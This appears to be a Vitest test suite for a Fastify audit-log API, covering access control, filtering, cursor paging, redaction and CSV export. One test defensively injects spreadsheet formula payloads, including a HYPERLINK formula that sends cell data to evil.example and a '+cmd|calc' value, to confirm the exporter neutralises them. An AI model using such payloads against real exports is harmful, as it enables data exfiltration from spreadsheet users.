import type { StoredRole } from '@escolinha/shared';
import type { FastifyInstance } from 'fastify';
import { afterAll, afterEach, beforeAll, describe, expect, it, vi } from 'vitest';
import { testConfig } from '../../../test/helpers/test-config.js';
import { startTestDatabase, type TestDatabase } from '../../../test/helpers/test-database.js';
import { createTestUser, type TestUser } from '../../../test/helpers/test-users.js';
import { buildApp } from '../../app.js';
import { createDb, type DbConnection } from '../../db/client.js';
import { auditLogs } from '../../db/schema/index.js';
import { createSession } from '../auth/auth.service.js';

const COOKIE = 'jp_session';
const BOM = '﻿';

interface ListBody {
  entries: {
    id: number;
    createdAt: string;
    action: string;
    actor: { userId: string; fullName: string } | null;
    changes: unknown[];
  }[];
  nextCursor: string | null;
}
interface ErrBody {
  error: { code: string };
}

let database: TestDatabase;
let connection: DbConnection;
let app: FastifyInstance;

let emailCounter = 0;
const nextEmail = () => `auditoria-${emailCounter++}@example.org`;

beforeAll(async () => {
  database = await startTestDatabase();
  connection = createDb(database.url);
  app = await buildApp({ config: testConfig(database.url), db: connection.db });
});

afterAll(async () => {
  await app.close();
  await connection.close();
  await database.stop();
});

const db = () => connection.db;

interface Caller {
  user: TestUser;
  cookie: string;
}

async function caller(roles: StoredRole[], fullName = 'Pessoa Logada'): Promise<Caller> {
  const user = await createTestUser(db(), {
    email: nextEmail(),
    password: 'Senha-Senha-1',
    fullName,
    roles,
  });
  const session = await createSession(db(), user.id, { ip: null, userAgent: null });
  return { user, cookie: session.token };
}

function get(url: string, who: Caller | null) {
  return app.inject({
    method: 'GET',
    url,
    headers: who ? { cookie: `${COOKIE}=${who.cookie}` } : {},
  });
}

const list = (who: Caller | null, query = '') => get(`/api/audit-logs${query}`, who);
const exportCsv = (who: Caller | null, query = '') => get(`/api/audit-logs/export${query}`, who);

interface Row {
  actorUserId?: string | null;
  action: string;
  entity: string;
  entityId?: string | null;
  changes?: unknown;
  ip?: string | null;
  createdAt: Date;
}

async function seed(rows: Row[]) {
  const inserted = await db()
    .insert(auditLogs)
    .values(
      rows.map((row) => ({
        actorUserId: row.actorUserId ?? null,
        action: row.action,
        entity: row.entity,
        entityId: row.entityId ?? null,
        changes: row.changes ?? {},
        ip: row.ip ?? null,
        createdAt: row.createdAt,
      })),
    )
    .returning({ id: auditLogs.id });
  return inserted.map((row) => row.id);
}

const at = (iso: string) => new Date(iso);
const TARGET = '22222222-2222-4222-8222-222222222222';

const NON_ADMINS: [string, StoredRole[]][] = [
  ['management', ['management']],
  ['coach', ['coach']],
  ['no roles', []],
];

describe.each([
  ['GET /api/audit-logs', list],
  ['GET /api/audit-logs/export', exportCsv],
])('%s access control', (_name, call) => {
  it('answers 401 unauthorized without a session', async () => {
    const response = await call(null);
    expect(response.statusCode).toBe(401);
    expect(response.json()).toEqual({
      error: { code: 'unauthorized', message: expect.any(String) as string },
    });
  });

  it.each(NON_ADMINS)('answers 403 forbidden for %s', async (_label, roles) => {
    const who = await caller(roles);
    const response = await call(who);
    expect(response.statusCode).toBe(403);
    expect(response.json<ErrBody>().error.code).toBe('forbidden');
  });

  it('answers 403 before validating the query for a non-admin', async () => {
    const who = await caller(['coach']);
    const response = await call(who, '?cursor=%%%');
    expect(response.statusCode).toBe(403);
  });

  it('is never cached', async () => {
    const admin = await caller(['admin']);
    const response = await call(admin);
    expect(response.statusCode).toBe(200);
    expect(response.headers['cache-control']).toBe('no-store');
  });
});

describe('GET /api/audit-logs', () => {
  it('lists newest first with the actor shown by name', async () => {
    const admin = await caller(['admin'], 'Ana Administradora');
    await seed([
      {
        actorUserId: admin.user.id,
        action: 'user.update',
        entity: 'user',
        entityId: TARGET,
        changes: { email: { before: 'a@x.org', after: 'b@x.org' } },
        ip: '203.0.113.9',
        createdAt: at('2026-03-01T12:00:00Z'),
      },
      {
        actorUserId: admin.user.id,
        action: 'role.grant',
        entity: 'user',
        entityId: TARGET,
        changes: { role: { before: null, after: 'coach' } },
        createdAt: at('2026-03-02T12:00:00Z'),
      },
    ]);
    const all = await list(admin, `?actor=${admin.user.id}`);
    expect(all.statusCode).toBe(200);
    const body = all.json<ListBody>();
    expect(body.entries.map((entry: { action: string }) => entry.action)).toEqual([
      'role.grant',
      'user.update',
    ]);
    expect(body.entries[0]).toMatchObject({
      createdAt: '2026-03-02T12:00:00.000Z',
      entity: 'user',
      entityId: TARGET,
      actor: { userId: admin.user.id, fullName: 'Ana Administradora' },
      ip: null,
      changes: [{ field: 'role', kind: 'changed', before: null, after: 'coach' }],
    });
    expect(body.entries[1]).toMatchObject({
      ip: '203.0.113.9',
      changes: [{ field: 'email', kind: 'changed', before: 'a@x.org', after: 'b@x.org' }],
    });
    expect(body.nextCursor).toBeNull();
  });

  it('shows a system action (no actor) with a null actor', async () => {
    const admin = await caller(['admin']);
    await seed([
      {
        action: 'user.invite',
        entity: 'seed-system',
        createdAt: at('2026-03-03T12:00:00Z'),
      },
    ]);
    const response = await list(admin, '?entity=seed-system');
    expect(response.json<ListBody>().entries).toHaveLength(1);
    expect(response.json<ListBody>().entries[0]?.actor).toBeNull();
    expect(response.json<ListBody>().entries[0]?.changes).toEqual([]);
  });

  it('filters by entity, action and actor', async () => {
    const admin = await caller(['admin'], 'Filtro Um');
    const other = await caller(['admin'], 'Filtro Dois');
    await seed([
      {
        actorUserId: admin.user.id,
        action: 'a.one',
        entity: 'filt-x',
        createdAt: at('2026-04-01T00:00:00Z'),
      },
      {
        actorUserId: other.user.id,
        action: 'a.one',
        entity: 'filt-y',
        createdAt: at('2026-04-02T00:00:00Z'),
      },
      {
        actorUserId: other.user.id,
        action: 'a.two',
        entity: 'filt-y',
        createdAt: at('2026-04-03T00:00:00Z'),
      },
    ]);
    const byEntity = await list(admin, '?entity=filt-y');
    expect(byEntity.json<ListBody>().entries).toHaveLength(2);
    const byAction = await list(admin, '?action=a.two');
    expect(byAction.json<ListBody>().entries).toHaveLength(1);
    const byActor = await list(admin, `?actor=${admin.user.id}&entity=filt-x`);
    expect(byActor.json<ListBody>().entries).toHaveLength(1);
    const combined = await list(admin, `?actor=${other.user.id}&entity=filt-y&action=a.one`);
    expect(combined.json<ListBody>().entries).toHaveLength(1);
    expect(combined.json<ListBody>().entries[0]?.actor?.fullName).toBe('Filtro Dois');
  });

  it('filters by date range, whole days in Brasília time, both ends included', async () => {
    const admin = await caller(['admin']);
    await seed([
      // 2026-05-09 23:59 in Brasília (UTC-3) is already 2026-05-10T02:59Z.
      { action: 'd.x', entity: 'dates', createdAt: at('2026-05-10T02:59:00Z') },
      // 2026-05-10 00:00 in Brasília.
      { action: 'd.x', entity: 'dates', createdAt: at('2026-05-10T03:00:00Z') },
      // 2026-05-11 23:59 in Brasília.
      { action: 'd.x', entity: 'dates', createdAt: at('2026-05-12T02:59:00Z') },
      // 2026-05-12 00:00 in Brasília.
      { action: 'd.x', entity: 'dates', createdAt: at('2026-05-12T03:00:00Z') },
    ]);
    const response = await list(admin, '?entity=dates&from=2026-05-10&to=2026-05-11');
    expect(response.statusCode).toBe(200);
    expect(
      response.json<ListBody>().entries.map((entry: { createdAt: string }) => entry.createdAt),
    ).toEqual(['2026-05-12T02:59:00.000Z', '2026-05-10T03:00:00.000Z']);
    const open = await list(admin, '?entity=dates&from=2026-05-12');
    expect(open.json<ListBody>().entries).toHaveLength(1);
  });

  it('pages with a cursor, newest first, without gaps or repeats', async () => {
    const admin = await caller(['admin']);
    await seed(
      Array.from({ length: 5 }, (_, index) => ({
        action: 'p.x',
        entity: 'paging',
        entityId: TARGET,
        changes: { n: { before: index, after: index + 1 } },
        createdAt: at(`2026-06-0${index + 1}T00:00:00Z`),
      })),
    );
    const first = await list(admin, '?entity=paging&limit=2');
    const firstBody = first.json<ListBody>();
    expect(firstBody.entries).toHaveLength(2);
    expect(firstBody.nextCursor).toEqual(expect.any(String));
    const second = await list(admin, `?entity=paging&limit=2&cursor=${firstBody.nextCursor}`);
    const third = await list(
      admin,
      `?entity=paging&limit=2&cursor=${second.json<ListBody>().nextCursor}`,
    );
    expect(third.json<ListBody>().nextCursor).toBeNull();
    const ids = [first, second, third].flatMap((page) =>
      page.json<ListBody>().entries.map((entry: { id: number }) => entry.id),
    );
    expect(ids).toHaveLength(5);
    expect(new Set(ids).size).toBe(5);
    expect(ids).toEqual([...ids].sort((a, b) => b - a));
  });

  it('has a null nextCursor when the page is exactly full and nothing follows', async () => {
    const admin = await caller(['admin']);
    await seed([
      { action: 'e.x', entity: 'exact', createdAt: at('2026-06-10T00:00:00Z') },
      { action: 'e.x', entity: 'exact', createdAt: at('2026-06-11T00:00:00Z') },
    ]);
    const response = await list(admin, '?entity=exact&limit=2');
    expect(response.json<ListBody>().entries).toHaveLength(2);
    expect(response.json<ListBody>().nextCursor).toBeNull();
  });

  it.each([
    ['a malformed cursor', '?cursor=not-a-cursor!!'],
    [
      'a cursor that decodes to a non-number',
      `?cursor=${Buffer.from('abc').toString('base64url')}`,
    ],
    ['a cursor that is too long', `?cursor=${'A'.repeat(200)}`],
    ['an actor that is not a uuid', '?actor=nope'],
    ['a date that is not a date', '?from=ontem'],
    ['a date that does not exist', '?to=2026-02-31'],
    ['a range that ends before it starts', '?from=2026-05-10&to=2026-05-01'],
    ['a limit of zero', '?limit=0'],
    ['a limit above the maximum', '?limit=101'],
    ['an empty action', '?action='],
  ])('answers 400 validation_failed for %s', async (_label, query) => {
    const admin = await caller(['admin']);
    const response = await list(admin, query);
    expect(response.statusCode).toBe(400);
    expect(response.json<ErrBody>().error.code).toBe('validation_failed');
  });

  it('returns a redacted field by name only, never a value', async () => {
    const admin = await caller(['admin']);
    await seed([
      {
        action: 'athlete.update',
        entity: 'redaction',
        changes: {
          allergies: { redacted: true },
          // A malformed stored value must still never leak.
          income: { redacted: true, before: 'SEGREDO-ANTES', after: 'SEGREDO-DEPOIS' },
          weird: 'SEGREDO-SOLTO',
          fullName: { before: 'A', after: 'B' },
        },
        createdAt: at('2026-07-01T00:00:00Z'),
      },
    ]);
    const response = await list(admin, '?entity=redaction');
    const [entry] = response.json<ListBody>().entries;
    expect(entry?.changes).toEqual(
      expect.arrayContaining([
        { field: 'allergies', kind: 'redacted' },
        { field: 'income', kind: 'redacted' },
        { field: 'weird', kind: 'redacted' },
        { field: 'fullName', kind: 'changed', before: 'A', after: 'B' },
      ]),
    );
    expect(response.body).not.toContain('SEGREDO');
  });
});

describe('GET /api/audit-logs/export', () => {
  it('sends a UTF-8 CSV attachment with a BOM and pt-BR headers', async () => {
    const admin = await caller(['admin'], 'José da Conceição');
    await seed([
      {
        actorUserId: admin.user.id,
        action: 'role.grant',
        entity: 'csv-basic',
        entityId: TARGET,
        changes: { role: { before: null, after: 'coach' } },
        ip: '203.0.113.5',
        createdAt: at('2026-08-01T15:30:00Z'),
      },
    ]);
    const response = await exportCsv(admin, '?entity=csv-basic');
    expect(response.statusCode).toBe(200);
    expect(response.headers['content-type']).toBe('text/csv; charset=utf-8');
    expect(response.headers['content-disposition']).toMatch(
      /^attachment; filename="auditoria-\d{4}-\d{2}-\d{2}\.csv"$/,
    );
    expect(response.headers['cache-control']).toBe('no-store');
    const text = response.body;
    expect(text.startsWith(BOM)).toBe(true);
    const lines = text.slice(BOM.length).split('\r\n');
    expect(lines[0]).toBe(
      '"Data e hora";"Autor";"Ação";"Entidade";"ID da entidade";"Alterações";"IP"',
    );
    expect(lines[1]).toBe(
      `"01/08/2026 12:30:00";"José da Conceição";"Papel concedido";"csv-basic";"${TARGET}";"role: (vazio) → coach";"203.0.113.5"`,
    );
    expect(lines[2]).toBe('');
  });

  describe('file name day', () => {
    afterEach(() => {
      vi.useRealTimers();
    });

    // 02:30 UTC is 23:30 the evening before in Rio Verde (UTC-03:00); 03:30 UTC is 00:30 the same day.
    // The clock is set within a day ahead so the session created above stays valid.
    function nextUtc(hour: number, minute: number): Date {
      const instant = new Date();
      instant.setUTCHours(hour, minute, 0, 0);
      if (instant.getTime() <= Date.now()) instant.setUTCDate(instant.getUTCDate() + 1);
      return instant;
    }
    const utcDay = (instant: Date) => instant.toISOString().slice(0, 10);

    it.each([
      [
        'at 23:30 in Rio Verde the file is named after the Rio Verde day, not the UTC day',
        2,
        30,
        -1,
      ],
      ['at 00:30 in Rio Verde the file is named after the same day', 3, 30, 0],
    ])('%s', async (_name, hour, minute, utcShift) => {
      const admin = await caller(['admin']);
      const instant = nextUtc(hour, minute);
      const expected = new Date(instant.getTime() + utcShift * 86_400_000);
      vi.useFakeTimers({ toFake: ['Date'], now: instant });
      const response = await exportCsv(admin);
      expect(response.statusCode).toBe(200);
      expect(response.headers['content-disposition']).toBe(
        `attachment; filename="auditoria-${utcDay(expected)}.csv"`,
      );
    });
  });

  it('applies the same filters as the list', async () => {
    const admin = await caller(['admin']);
    await seed([
      { action: 'csv.keep', entity: 'csv-filter', createdAt: at('2026-08-02T12:00:00Z') },
      { action: 'csv.drop', entity: 'csv-filter', createdAt: at('2026-08-02T12:00:00Z') },
    ]);
    const response = await exportCsv(admin, '?entity=csv-filter&action=csv.keep');
    const lines = response.body.slice(BOM.length).trimEnd().split('\r\n');
    expect(lines).toHaveLength(2);
    expect(lines[1]).toContain('csv.keep');
  });

  it('neutralises a formula in a person name and keeps the cell quoted', async () => {
    const evil = '=HYPERLINK("http://evil.example/?x="&A1;"clique")';
    const admin = await caller(['admin'], evil);
    await seed([
      {
        actorUserId: admin.user.id,
        action: 'person.update',
        entity: 'csv-evil',
        changes: { fullName: { before: '+cmd|calc', after: '@SUM(1)' } },
        createdAt: at('2026-08-03T12:00:00Z'),
      },
    ]);
    const response = await exportCsv(admin, '?entity=csv-evil');
    const row = response.body.slice(BOM.length).split('\r\n')[1]!;
    expect(row).toContain(`"'=HYPERLINK(""http://evil.example/?x=""&A1;""clique"")"`);
    // No cell may start with a formula character.
    expect(row).not.toMatch(/(^|;)"[=+\-@\t\r]/);
  });

  it('never writes a redacted value', async () => {
    const admin = await caller(['admin']);
    await seed([
      {
        action: 'athlete.update',
        entity: 'csv-redact',
        changes: {
          allergies: { redacted: true, before: 'SEGREDO-ANTES', after: 'SEGREDO-DEPOIS' },
        },
        createdAt: at('2026-08-04T12:00:00Z'),
      },
    ]);
    const response = await exportCsv(admin, '?entity=csv-redact');
    expect(response.body).toContain('allergies: (alterado)');
    expect(response.body).not.toContain('SEGREDO');
  });

  it('exports every row, not just the first batch', async () => {
    const admin = await caller(['admin']);
    await seed(
      Array.from({ length: 1105 }, (_, index) => ({
        action: 'bulk.x',
        entity: 'csv-bulk',
        changes: { n: { before: index, after: index + 1 } },
        createdAt: at('2026-09-01T00:00:00Z'),
      })),
    );
    const response = await exportCsv(admin, '?entity=csv-bulk');
    const lines = response.body.slice(BOM.length).trimEnd().split('\r\n');
    expect(lines).toHaveLength(1106);
  });

  it('answers 400 validation_failed for a bad filter, as JSON', async () => {
    const admin = await caller(['admin']);
    const response = await exportCsv(admin, '?from=ontem');
    expect(response.statusCode).toBe(400);
    expect(response.json<ErrBody>().error.code).toBe('validation_failed');
  });

  it('answers 400 as JSON, before streaming, for a null character in a text filter', async () => {
    const admin = await caller(['admin']);
    const response = await exportCsv(admin, '?entity=a%00b');
    expect(response.statusCode).toBe(400);
    expect(response.headers['content-type']).not.toContain('text/csv');
    expect(response.json<ErrBody>().error.code).toBe('validation_failed');
  });
});

describe('a null character in the text filters', () => {
  it.each([
    ['entity', '?entity=a%00b'],
    ['action', '?action=a%00b'],
  ])('answers 400 validation_failed for %s on the list', async (_name, query) => {
    const admin = await caller(['admin']);
    const response = await list(admin, query);
    expect(response.statusCode).toBe(400);
    expect(response.json<ErrBody>().error.code).toBe('validation_failed');
  });
});
